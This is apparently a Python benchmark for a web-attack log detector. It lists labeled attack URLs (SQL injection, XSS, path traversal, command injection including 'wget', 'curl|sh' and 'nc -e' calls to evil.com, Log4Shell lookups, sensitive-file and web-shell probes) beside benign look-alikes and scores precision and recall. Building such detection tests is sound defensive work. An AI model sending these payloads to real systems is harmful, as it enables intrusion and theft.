"""Labeled benchmark for the web-attack detector (self-authored, see README caveat). Run: python dev/bench_web.py"""
import os, sys, json
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import core

ATTACK = [
 ("sqli","/item?id=1 UNION SELECT NULL,NULL--"),("sqli","/item?id=1%20union%20all%20select%201,2,3"),
 ("sqli","/login?user=admin'--"),("sqli","/item?id=1' OR '1'='1"),("sqli","/item?id=1 or 1=1"),
 ("sqli","/item?id=1;WAITFOR DELAY '0:0:5'"),("sqli","/item?id=1 AND SLEEP(5)"),("sqli","/q?x=1'; DROP TABLE users;--"),
 ("sqli","/item?id=1 /*!50000UNION*/ SELECT 1"),("sqli","/item?id=1+UN/**/ION+SEL/**/ECT+1"),
 ("sqli","/item?id=%2527%2520OR%25201%253D1"),("sqli","/item?id=(SELECT 1 FROM (SELECT SLEEP(5))a)"),
 ("sqli","/item?id=1 AND 1=CONVERT(int,@@version)"),("sqli","/item?id=1' AND extractvalue(1,concat(0x7e,version()))--"),
 ("sqli","/item?id=1 AND (SELECT COUNT(*) FROM information_schema.tables)>0"),("sqli","/item?id=1%27%20OR%20%271%27=%271"),
 ("xss","/s?q=<script>alert(1)</script>"),("xss","/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
 ("xss","/s?q=<img src=x onerror=alert(1)>"),("xss","/s?q=javascript:alert(1)"),("xss","/s?q=<svg/onload=alert(1)>"),
 ("xss","/s?q=\"><script>x</script>"),("xss","/s?q=%3Csvg%20onload%3Dalert(1)%3E"),("xss","/s?q=<ScRiPt>alert(1)</ScRiPt>"),
 ("xss","/s?q=%253Cscript%253Ealert(1)%253C/script%253E"),("xss","/s?q=<iframe src=javascript:alert(1)>"),
 ("trav","/dl?f=../../../../etc/passwd"),("trav","/dl?f=..%2f..%2fetc%2fpasswd"),("trav","/dl?f=%2e%2e/%2e%2e/windows/win.ini"),
 ("trav","/dl?f=....//....//etc/passwd"),("trav","/dl?f=%252e%252e%252fetc%252fpasswd"),("trav","/dl?f=..\\..\\windows\\system32\\cmd.exe"),
 ("trav","/dl?f=/etc/shadow"),
 ("cmd","/p?cmd=;cat /etc/passwd"),("cmd","/p?ip=127.0.0.1|whoami"),("cmd","/p?q=$(id)"),("cmd","/p?x=${jndi:ldap://evil.com/a}"),
 ("cmd","/p?x=`id`"),("cmd","/up.php?cmd=wget http://evil.com/x.sh"),("cmd","/p?ip=127.0.0.1%3Bcat%20/etc/passwd"),
 ("cmd","/p?a=1&b=;nc -e /bin/sh 10.0.0.1 4444"),
 ("sens","/.env"),("sens","/.git/config"),("sens","/wp-config.php.bak"),("sens","/phpmyadmin/"),("sens","/server-status"),
 ("sens","/.aws/credentials"),("sens","/backup.sql"),("sens","/.htaccess"),
 ("shell","/uploads/c99.php"),("shell","/images/shell.php?cmd=id"),("shell","/uploads/x.jsp"),
]
BENIGN = [
 "/","/index.html","/products?category=shoes&sort=price","/search?q=how+to+select+a+laptop","/search?q=union+station+hours",
 "/blog/2026/11/ids-vs-ips","/api/v1/users/123","/static/js/app.min.js?v=1.2.3","/login","/assets/img/logo.png",
 "/search?q=cat+food","/search?q=id+card+template","/docs/shell-scripting-guide","/products?id=15","/download/report.pdf",
 "/search?q=alert+system","/contact","/sitemap.xml","/robots.txt","/favicon.ico","/api/search?q=O'Reilly+books",
 "/search?q=rock+'n'+roll","/blog/or-and-logic-gates","/search?q=how+to+use+sleep()+in+python","/wiki/Cross-site_scripting",
 "/knowledge/sql-injection-prevention","/admin/dashboard","/.well-known/acme-challenge/abc123","/wp-admin/admin-ajax.php",
 "/shop?price=10--20","/search?q=1+or+2+bedroom+apartments","/api/orders?status=open&limit=50","/cart/add?sku=A-100&qty=2",
 "/images/products/shoe-01.jpg","/css/site.css?ver=5","/news?page=2","/search?q=whoami+meaning","/search?q=cat+/+dog+care",
 "/blog/how-the-etc-folder-works","/search?q=curl+vs+wget","/api/export?format=csv","/user/profile?tab=settings",
 "/search?q=select+case+when+example","/support/ticket/55821","/videos/watch?v=dQw4w9WgXcQ","/search?q=javascript+tutorial",
 "/search?q=%3Cb%3Ebold%3C/b%3E+html+tag","/en/about-us","/app/#/dashboard","/downloads/setup-1.2.exe","/search?q=drop+shipping+business",
 "/api/v2/products?filter[brand]=nike","/search?q=union+jack+flag","/search?q=sql+injection+cheat+sheet","/auth/callback?code=abc&state=xyz",
 "/search?q=benchmark(2024)+results","/files/report_2026-11.pdf","/search?q=passwd+reset+help","/blog/10-tips-for-bash-beginners",
]
HOLD_ATTACK = [
 ("sqli","/news?id=5 ORDER BY 10--"),("sqli","/news?id=5%0aUNION%0aSELECT%0a1,2"),("sqli","/acct?name=x' OR 'a'='a"),
 ("sqli","/acct?id=1 AND 1=1 UNION ALL SELECT user(),2"),("sqli","/p?id=1'; EXEC xp_cmdshell('dir')--"),
 ("sqli","/p?id=1 AND IF(1=1,SLEEP(3),0)"),("sqli","/p?cat=1%20AND%20SLEEP(4)"),("sqli","/p?id=-1 UNION SELECT table_name FROM information_schema.tables"),
 ("xss","/c?msg=<img src=1 onerror=prompt(1)>"),("xss","/c?msg=%3Cimg%20src%3D1%20onerror%3Dalert(1)%3E"),
 ("xss","/c?msg=<body onload=alert(1)>"),("xss","/c?n=<script src=//evil.com/x.js></script>"),("xss","/c?n='-alert(document.cookie)-'"),
 ("trav","/get?file=../../../etc/hosts/../passwd"),("trav","/get?file=%2e%2e%2f%2e%2e%2fetc%2fshadow"),("trav","/get?p=..%5c..%5cwindows%5cwin.ini"),
 ("trav","/get?f=/etc/passwd%00.png"),
 ("cmd","/run?c=ping -c 1 127.0.0.1;id"),("cmd","/run?c=a%7Ccat%20/etc/passwd"),("cmd","/run?c=$(curl http://evil.com/s|sh)"),
 ("cmd","/run?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.com%2Fa%7D"),
 ("sens","/.git/HEAD"),("sens","/config/.env.production"),("sens","/.svn/entries"),("sens","/backup.zip"),("sens","/web.config"),
 ("shell","/wp-content/uploads/2026/shell.php"),("shell","/images/webshell.aspx"),
]
HOLD_BENIGN = [
 "/news?id=5&page=2","/search?q=order+by+price","/search?q=select+committee+report","/search?q=drop+down+menu+css","/search?q=cat+and+dog+photos",
 "/blog/understanding-union-types-in-typescript","/docs/api/sleep-endpoint","/support?q=password+reset+steps","/help/how-to-use-curl","/shop/women%27s-shoes",
 "/search?q=it%27s+raining","/search?q=Q%26A+session","/profile/john.o'brien","/search?q=1%3D1+math+problem","/static/fonts/roboto.woff2",
 "/search?q=net+user+command+explained","/search?q=what+is+xss","/api/v1/items?select=name,price&order=asc","/api/graphql","/events/2026-11-21/calendar",
 "/search?q=ping+test+online","/downloads/ids-handbook.pdf","/downloads/config-guide.pdf","/uploads/photo-123.jpg","/tag/shell-scripting",
 "/api/report?from=2026-01-01&to=2026-11-21","/search?q=or+and+not+gates","/forum/thread/12345#post-9","/images/banner.png?w=800&h=200","/search?q=%E0%A4%B9%E0%A4%BF%E0%A4%A8%E0%A5%8D%E0%A4%A6%E0%A5%80",
]
def run(attack=None, benign=None):
    attack = ATTACK if attack is None else attack
    benign = BENIGN if benign is None else benign
    lines=[];labels=[]
    for i,(k,p) in enumerate(attack):
        ip="10.9.%d.%d"%(i//250,i%250+1)
        lines.append('%s - - [21/Nov/2026:10:00:00 +0000] "GET %s HTTP/1.1" 200 512 "-" "Mozilla/5.0"'%(ip,p.replace(" ","%20") if False else p)); labels.append((1,k,p,ip))
    for i,p in enumerate(benign):
        ip="10.8.%d.%d"%(i//250,i%250+1)
        lines.append('%s - - [21/Nov/2026:10:00:00 +0000] "GET %s HTTP/1.1" 200 512 "-" "Mozilla/5.0"'%(ip,p)); labels.append((0,"benign",p,ip))
    res=core.analyze_log("\n".join(lines))
    flagged={f["ioc"] for f in res["findings"]}
    tp=fp=fn=tn=0;miss=[];falsepos=[]
    for y,k,p,ip in labels:
        hit=ip in flagged
        if y and hit: tp+=1
        elif y: fn+=1; miss.append((k,p))
        elif hit: fp+=1; falsepos.append(p)
        else: tn+=1
    prec=tp/(tp+fp) if tp+fp else 0; rec=tp/(tp+fn)
    out=dict(tp=tp,fp=fp,fn=fn,tn=tn,precision=round(prec*100,1),recall=round(rec*100,1),f1=round(200*prec*rec/(prec+rec),1),fpr=round(100*fp/(fp+tn),1),n_attack=len(attack),n_benign=len(benign))
    return out,miss,falsepos
if __name__=="__main__":
    for name,(a,b) in (("DEV",(None,None)),("HOLDOUT",(HOLD_ATTACK,HOLD_BENIGN))):
        o,m,f=run(a,b); print(name,json.dumps(o)); print(" MISSED:");[print("   ",x) for x in m]; print(" FALSE POS:");[print("   ",x) for x in f]
